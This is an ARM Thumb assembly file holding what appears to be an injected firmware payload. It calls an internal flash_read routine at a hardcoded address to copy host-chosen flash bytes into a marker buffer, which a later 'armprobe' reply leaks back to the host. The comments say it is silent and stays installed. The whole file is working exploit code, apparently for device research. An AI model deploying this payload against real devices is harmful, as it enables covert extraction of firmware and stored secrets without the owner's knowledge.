.syntax unified
.thumb
.thumb_func
.global _start

/* Flash read-back, Thumb entry.  The host appends {u32 flash_addr,
 * u16 len} (len <= 8).  Reads into 0x405E18 (marker[8:16], which the
 * next armprobe reply carries at body offset 63) through
 * flash_read(addr, dest, len) at 0xCCAD9 and stores the return code at
 * 0x405E14.  Silent; the gadget stays installed. */
_start:
    push    {r4, r5, r6, r7, lr}
    adds    r4, r3, #0             /* r4 = value pointer             */
    adds    r4, #0                 /* patched: header offset         */
    ldr     r0, [r4]                /* flash address                  */
    ldrh    r2, [r4, #4]            /* length                          */
    movs    r1, #0x40
    lsls    r1, r1, #8
    adds    r1, #0x5E
    lsls    r1, r1, #8
    adds    r1, #0x18               /* r1 = 0x00405E18 destination    */
    movs    r5, #0x0C
    lsls    r5, r5, #8
    adds    r5, #0xCA
    lsls    r5, r5, #8
    adds    r5, #0xD9               /* r5 = 0x00CCAD9                 */
    blx     r5                      /* flash_read(addr, dest, len)    */
    movs    r4, #0x40
    lsls    r4, r4, #8
    adds    r4, #0x5E
    lsls    r4, r4, #8
    adds    r4, #0x14               /* r4 = 0x00405E14                */
    str     r0, [r4]                /* marker[4:8] = return code      */
    pop     {r4, r5, r6, r7, pc}
hdr:
    /* Host appends: u32 flash address, u16 length. */
